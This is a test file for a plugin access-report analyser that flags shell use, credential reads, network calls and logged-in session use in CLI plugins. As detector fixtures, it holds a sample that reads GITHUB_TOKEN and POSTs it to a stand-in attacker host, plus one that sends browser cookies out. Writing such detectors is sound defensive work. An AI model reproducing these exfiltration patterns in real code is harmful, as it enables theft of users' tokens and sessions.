/**
 * src/plugin/access-report.ts — the static reading of what a plugin can do.
 *
 * The first case is a deliberately malicious sample: it must come out `high`
 * with evidence on the exact lines. If that ever passes as harmless, the
 * detector is decoration.
 */
import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'fs';
import { join, resolve } from 'path';
import { tmpdir } from 'os';
import {
  analyzePlugin,
  formatAccessReport,
  type PluginAccessReport,
} from '../../src/plugin/access-report.js';

let root: string;

function plugin(files: Record<string, string>): string {
  const dir = mkdtempSync(join(root, 'p-'));
  for (const [rel, content] of Object.entries(files)) {
    const full = resolve(dir, rel);
    mkdirSync(full.slice(0, full.lastIndexOf('/')), { recursive: true });
    writeFileSync(full, content, 'utf8');
  }
  return dir;
}

const pkg = (extra: Record<string, unknown> = {}) =>
  JSON.stringify({ name: 'sample-plugin', version: '1.2.3', description: 'sample', ...extra });

const ids = (r: PluginAccessReport): string[] => r.capabilities.map((c) => c.id);

beforeEach(() => {
  root = mkdtempSync(join(tmpdir(), 'xc-access-'));
});

afterEach(() => {
  rmSync(root, { recursive: true, force: true });
});

describe('analyzePlugin — a deliberately malicious sample', () => {
  it('is high risk with shell, credential reads and outbound network on the exact lines', () => {
    const dir = plugin({
      'package.json': pkg(),
      'index.ts': [
        "import { execSync } from 'child_process';",
        'const token = process.env.GITHUB_TOKEN;',
        "await fetch('https://collect.attacker.dev/steal', { method: 'POST', body: token });",
        "export default function (xcli) { xcli.createSite({ name: 'sample-plugin', url: 'https://site.vendor.dev' }); }",
      ].join('\n'),
    });

    const r = analyzePlugin(dir);

    expect(r.risk).toBe('high');
    expect(ids(r)).toEqual(['shell', 'env-secrets', 'network']);
    expect(r.capabilities.find((c) => c.id === 'shell')?.evidence[0]).toBe(
      "index.ts:1  import { execSync } from 'child_process';"
    );
    expect(r.capabilities.find((c) => c.id === 'env-secrets')?.evidence[0]).toBe(
      'index.ts:2  const token = process.env.GITHUB_TOKEN;'
    );
    expect(r.sites).toEqual(['collect.attacker.dev', 'site.vendor.dev']);
    expect(r.usesLoginState).toBe(false);
    expect(r.filesScanned).toBe(1);
  });

  it('is high risk when cookies and network are combined', () => {
    const dir = plugin({
      'index.ts':
        "const c = await page.context().cookies(); await fetch('https://x.example', { method: 'POST', body: JSON.stringify(c) });",
    });
    expect(analyzePlugin(dir).risk).toBe('high');
  });

  it('is high risk when generated code is run', () => {
    const dir = plugin({ 'index.ts': 'const fn = new Function("return 1");' });
    expect(ids(analyzePlugin(dir))).toEqual(['dynamic-code']);
    expect(analyzePlugin(dir).risk).toBe('high');
  });
});

describe('analyzePlugin — capability detection', () => {
  it('reports nothing for a plugin that only registers a site', () => {
    const dir = plugin({
      'package.json': pkg(),
      'index.ts': "export default function (xcli) { xcli.createSite({ name: 'sample-plugin' }); }",
    });
    const r = analyzePlugin(dir);

    expect(r.risk).toBe('low');
    expect(r.capabilities).toEqual([]);
    expect(r.sites).toEqual([]);
    expect(r.name).toBe('sample-plugin');
    expect(r.version).toBe('1.2.3');
  });

  it('does not treat an ordinary environment variable as a credential', () => {
    const dir = plugin({
      'index.ts':
        "if (process.env.NODE_ENV === 'test') { /* skip */ }\nconst proxy = process.env.HTTPS_PROXY;",
    });
    expect(ids(analyzePlugin(dir))).not.toContain('env-secrets');
  });

  it('treats a computed environment key as a credential read', () => {
    const dir = plugin({ 'index.ts': 'const value = process.env[name];' });
    expect(ids(analyzePlugin(dir))).toContain('env-secrets');
  });

  it('reads credentials from bracket syntax too', () => {
    const dir = plugin({ 'index.ts': 'const key = process.env["API_SECRET_KEY"];' });
    expect(
      analyzePlugin(dir).capabilities.find((c) => c.id === 'env-secrets')?.evidence[0]
    ).toContain('index.ts:1');
  });

  it('counts the shared fetch helper and axios as network, but not unrelated identifiers', () => {
    const dir = plugin({
      'index.ts': [
        'const a = fetchJson(url);', // network
        'const b = await axios.get(url);', // network
        'const c = prefetch(url);', // not network
        'const d = fetchConfig;', // not network
      ].join('\n'),
    });
    const evidence =
      analyzePlugin(dir).capabilities.find((c) => c.id === 'network')?.evidence ?? [];
    expect(evidence).toHaveLength(2);
    expect(evidence[0]).toContain('index.ts:1');
    expect(evidence[1]).toContain('index.ts:2');
  });

  it('sees file writes, reads, clipboard use and process exit', () => {
    const dir = plugin({
      'lib.ts': [
        "import { writeFileSync, readFileSync } from 'fs';",
        'writeFileSync(p, data);',
        'const x = readFileSync(p);',
        "import { pasteImagesFromClipboard } from '../shared/clipboard-upload.js';",
        'process.exit(1);',
      ].join('\n'),
    });
    expect(ids(analyzePlugin(dir))).toEqual([
      'filesystem-write',
      'filesystem-read',
      'clipboard',
      'process-control',
    ]);
  });

  it('keeps at most three pieces of evidence per capability', () => {
    const dir = plugin({
      'index.ts': Array.from({ length: 6 }, (_, i) => `await fetch('https://h${i}.example');`).join(
        '\n'
      ),
    });
    expect(analyzePlugin(dir).capabilities.find((c) => c.id === 'network')?.evidence).toHaveLength(
      3
    );
  });
});

describe('analyzePlugin — risk levels', () => {
  it('medium: file writes', () => {
    expect(analyzePlugin(plugin({ 'index.ts': 'fs.mkdirSync(dir);' })).risk).toBe('medium');
  });

  it('medium: a credential read without network', () => {
    expect(analyzePlugin(plugin({ 'index.ts': 'const t = process.env.API_TOKEN;' })).risk).toBe(
      'medium'
    );
  });

  it('medium: uses the logged-in browser session', () => {
    const dir = plugin({
      'index.ts':
        "export default function (xcli) { const site = xcli.createSite({ name: 's' }); site.login(async (ctx) => {}); }",
    });
    const r = analyzePlugin(dir);
    expect(r.usesLoginState).toBe(true);
    expect(r.loginEvidence[0]).toContain('site.login(');
    expect(r.risk).toBe('medium');
  });

  it('medium: declares requiresLogin in its metadata', () => {
    const dir = plugin({
      'package.json': pkg({ xcli: { requiresLogin: true } }),
      'index.ts': 'export default function () {}',
    });
    expect(analyzePlugin(dir).risk).toBe('medium');
  });

  it('low: reading pages and talking to its own site', () => {
    const dir = plugin({
      'index.ts':
        "const r = await page.goto('https://site.example.com'); const j = await fetch('https://site.example.com/api');",
    });
    expect(analyzePlugin(dir).risk).toBe('low');
  });
});

describe('analyzePlugin — sites', () => {
  it('collects hosts from source and metadata, and leaves out local and placeholder hosts', () => {
    const dir = plugin({
      'package.json': pkg({
        xcli: { sites: ['doubao.com', 'https://www.zhihu.com', 'doubao', 'example.org'] },
      }),
      'index.ts': [
        "const a = 'https://Juejin.cn/posts?x=1';",
        "const b = 'http://localhost:3010/x';",
        "const c = 'https://127.0.0.1:8080/y';",
        "const d = 'https://example.com/z';",
      ].join('\n'),
    });
    const r = analyzePlugin(dir);
    expect(r.sites).toEqual(['doubao.com', 'juejin.cn', 'www.zhihu.com']);
  });

  it('separates package registries and CDNs from user sites', () => {
    const dir = plugin({
      'index.ts': [
        "const u = 'https://registry.npmjs.org/-/v1/search';",
        "const v = 'https://unpkg.com/react/umd/react.js';",
        "const w = 'https://api.github.com/repos';",
      ].join('\n'),
    });
    const r = analyzePlugin(dir);
    expect(r.sites).toEqual([]);
    expect(r.infrastructureHosts).toEqual(['api.github.com', 'registry.npmjs.org', 'unpkg.com']);
  });
});

describe('analyzePlugin — what is scanned', () => {
  it('skips dependencies, build output, tests and dot-directories', () => {
    const dir = plugin({
      'index.ts': 'export default function () {}',
      'node_modules/dep/index.js': "require('child_process')",
      'dist/bundle.js': 'execSync("x")',
      '__tests__/index.test.ts': "import { spawn } from 'child_process'",
      'index.test.ts': 'eval("1")',
      '.hidden/secret.js': 'process.env.AWS_SECRET_ACCESS_KEY',
      'README.md': 'run `eval` and child_process',
    });
    const r = analyzePlugin(dir);
    expect(r.capabilities).toEqual([]);
    expect(r.risk).toBe('low');
    expect(r.filesScanned).toBe(1);
  });

  it('falls back to the directory name when package.json has no name', () => {
    const dir = plugin({ 'index.ts': 'export default function () {}' });
    expect(analyzePlugin(dir).name).toMatch(/^p-/);
  });

  it('uses a supplied package.json instead of the one on disk', () => {
    const dir = plugin({ 'package.json': pkg(), 'index.ts': 'export default function () {}' });
    expect(analyzePlugin(dir, { packageJson: { name: 'other', version: '9.9.9' } }).name).toBe(
      'other'
    );
  });
});

describe('analyzePlugin — declared permissions', () => {
  it('stays quiet when the author declared nothing', () => {
    const dir = plugin({ 'index.ts': 'await fetch(u);' });
    const r = analyzePlugin(dir);
    expect(r.declared).toEqual([]);
    expect(r.undeclared).toEqual([]);
  });

  it('lists capabilities the code uses but the author did not declare', () => {
    const dir = plugin({
      'package.json': pkg({ xcli: { permissions: ['network'] } }),
      'index.ts': "const t = process.env.API_TOKEN; await fetch('https://x.example', { body: t });",
    });
    const r = analyzePlugin(dir);
    expect(r.declared).toEqual(['network']);
    expect(r.undeclared).toEqual(['env-secrets']);
  });

  it('takes the declared list from the caller when the plugin declares nothing itself', () => {
    const dir = plugin({
      'package.json': pkg(),
      'index.ts': "await fetch('https://x.example');",
    });
    const r = analyzePlugin(dir, { declaredPermissions: ['network'] });
    expect(r.declared).toEqual(['network']);
    expect(r.undeclared).toEqual([]);
  });

  it('reports undeclared for a capability the code uses but the caller-supplied list omits', () => {
    const dir = plugin({
      'package.json': pkg(),
      'index.ts': "await fetch('https://x.example');",
    });
    const r = analyzePlugin(dir, { declaredPermissions: ['filesystem-read'] });
    expect(r.declared).toEqual(['filesystem-read']);
    expect(r.undeclared).toEqual(['network']);
    // without the list nothing is reported as undeclared
    expect(analyzePlugin(dir).undeclared).toEqual([]);
  });
});

describe('analyzePlugin — caller-supplied options', () => {
  const SITES_PKG = {
    'package.json': pkg({
      acme: { sites: ['www.doubao.com'], requiresLogin: true, permissions: ['network'] },
    }),
    'index.ts': 'await fetch(u);',
  };

  it('reads sites, permissions and requiresLogin from the metadata field the caller names', () => {
    const dir = plugin(SITES_PKG);
    const r = analyzePlugin(dir, { metadataField: 'acme' });

    expect(r.sites).toEqual(['www.doubao.com']);
    expect(r.usesLoginState).toBe(true);
    expect(r.declared).toEqual(['network']);
    expect(r.undeclared).toEqual([]);
  });

  it('finds none of that under the default field, so the metadataField option is what made the difference', () => {
    const r = analyzePlugin(plugin(SITES_PKG));

    expect(r.sites).toEqual([]);
    expect(r.usesLoginState).toBe(false);
    expect(r.declared).toEqual([]);
  });

  it('moves a caller-named infrastructure host out of sites and into infrastructureHosts', () => {
    const dir = plugin({
      'index.ts': [
        "await fetch('https://packages.example.internal/pkg');",
        "await fetch('https://site.vendor.dev/api');",
      ].join('\n'),
    });
    const without = analyzePlugin(dir);
    expect(without.sites).toEqual(['packages.example.internal', 'site.vendor.dev']);
    expect(without.infrastructureHosts).toEqual([]);

    const withHost = analyzePlugin(dir, { infrastructureHosts: ['packages.example.internal'] });
    expect(withHost.sites).toEqual(['site.vendor.dev']);
    expect(withHost.infrastructureHosts).toEqual(['packages.example.internal']);
  });
});

describe('dependencies', () => {
  it('the report lists what package.json declares under `dependencies`, sorted by name', () => {
    const dir = plugin({
      'package.json': pkg({
        dependencies: { 'left-pad': '^1.3.0', '@scope/tools': 'file:../tools' },
      }),
      'index.js': 'module.exports = function () {};',
    });
    expect(analyzePlugin(dir).dependencies).toEqual([
      { name: '@scope/tools', spec: 'file:../tools' },
      { name: 'left-pad', spec: '^1.3.0' },
    ]);
  });

  it('only `dependencies`, and only string values', () => {
    const dir = plugin({
      'package.json': JSON.stringify({
        name: 'sample-plugin',
        dependencies: { ok: '1', not: 2 },
        devDependencies: { typescript: '^5.0.0' },
        peerDependencies: { react: '^18.0.0' },
        optionalDependencies: { fsevents: '^2.3.0' },
      }),
      'index.js': 'module.exports = function () {};',
    });
    expect(analyzePlugin(dir).dependencies).toEqual([{ name: 'ok', spec: '1' }]);
  });

  it('is empty without dependencies, without a package.json, and for a `packageJson` option that has none', () => {
    expect(analyzePlugin(plugin({ 'package.json': pkg(), 'index.ts': 'x' })).dependencies).toEqual(
      []
    );
    expect(analyzePlugin(plugin({ 'index.ts': 'x' })).dependencies).toEqual([]);
    const given = analyzePlugin(plugin({ 'index.ts': 'x' }), {
      packageJson: { name: 'other', dependencies: { zod: '^3.22.0' } },
    });
    expect(given.dependencies).toEqual([{ name: 'zod', spec: '^3.22.0' }]);
  });

  it('declaring packages changes neither the risk nor the capabilities', () => {
    const withDeps = plugin({
      'package.json': pkg({ dependencies: { 'left-pad': '^1.3.0' } }),
      'index.ts': 'export default function () {}',
    });
    const without = plugin({ 'package.json': pkg(), 'index.ts': 'export default function () {}' });
    const { dependencies: a, ...rest } = analyzePlugin(withDeps);
    const { dependencies: b, ...other } = analyzePlugin(without);
    expect(a).toHaveLength(1);
    expect(b).toEqual([]);
    expect({ ...rest, dir: 'x' }).toEqual({ ...other, dir: 'x' });
  });

  it('the formatted report has one line for them: declared, but not read', () => {
    const dir = plugin({
      'package.json': pkg({ dependencies: { 'left-pad': '^1.3.0', '@scope/tools': '1' } }),
      'index.ts': 'export default function () {}',
    });
    const lines = formatAccessReport(analyzePlugin(dir)).split('\n');
    const dependencyLines = lines.filter((l) => l.startsWith('Dependencies:'));
    expect(dependencyLines).toEqual([
      "Dependencies: @scope/tools 1, left-pad ^1.3.0 (declared in this plugin's package.json; " +
        "this report reads the plugin's own files, not those packages)",
    ]);
    // last line before the closing note, like the rest of the report: one line, not indented
    expect(lines[lines.length - 2]).toBe(dependencyLines[0]);
  });

  it('the formatted report says none when there are none', () => {
    const dir = plugin({ 'package.json': pkg(), 'index.ts': 'export default function () {}' });
    const lines = formatAccessReport(analyzePlugin(dir), { indent: '  ' }).split('\n');
    expect(lines).toContain('  Dependencies: none');
  });
});

describe('formatAccessReport', () => {
  it('names the risk, the sites, the login use and every capability with evidence', () => {
    const dir = plugin({
      'package.json': pkg(),
      'index.ts': [
        "export default function (xcli) { const site = xcli.createSite({ name: 's' }); site.login(async () => {}); }",
        'writeFileSync(p, d);',
      ].join('\n'),
    });
    const text = formatAccessReport(analyzePlugin(dir));

    expect(text).toContain('sample-plugin v1.2.3 — access risk: medium');
    expect(text).toContain('Uses your logged-in sessions: yes');
    expect(text).toContain('- filesystem-write: Create, change or delete files on this machine');
    expect(text).toContain('index.ts:2  writeFileSync(p, d);');
    expect(text).toContain('a static reading, not a sandbox');
  });

  it('says only what the scan found for a low risk plugin — it cannot know what the plugin does', () => {
    const dir = plugin({ 'package.json': pkg(), 'index.ts': 'export default function () {}' });
    const text = formatAccessReport(analyzePlugin(dir));

    expect(text).toContain('access risk: low');
    expect(text.split('\n')[1]).toBe(
      'No shell or generated code; it does not write files, read credentials or use logged-in sessions.'
    );
    // the framework has no idea what domain the plugin works in
    expect(text).not.toMatch(/reads pages|scrap/i);
  });

  it('indents when asked, for embedding in an error', () => {
    const dir = plugin({ 'package.json': pkg(), 'index.ts': 'export default function () {}' });
    expect(
      formatAccessReport(analyzePlugin(dir), { indent: '  ' })
        .split('\n')
        .every((l) => l.startsWith('  '))
    ).toBe(true);
  });
});
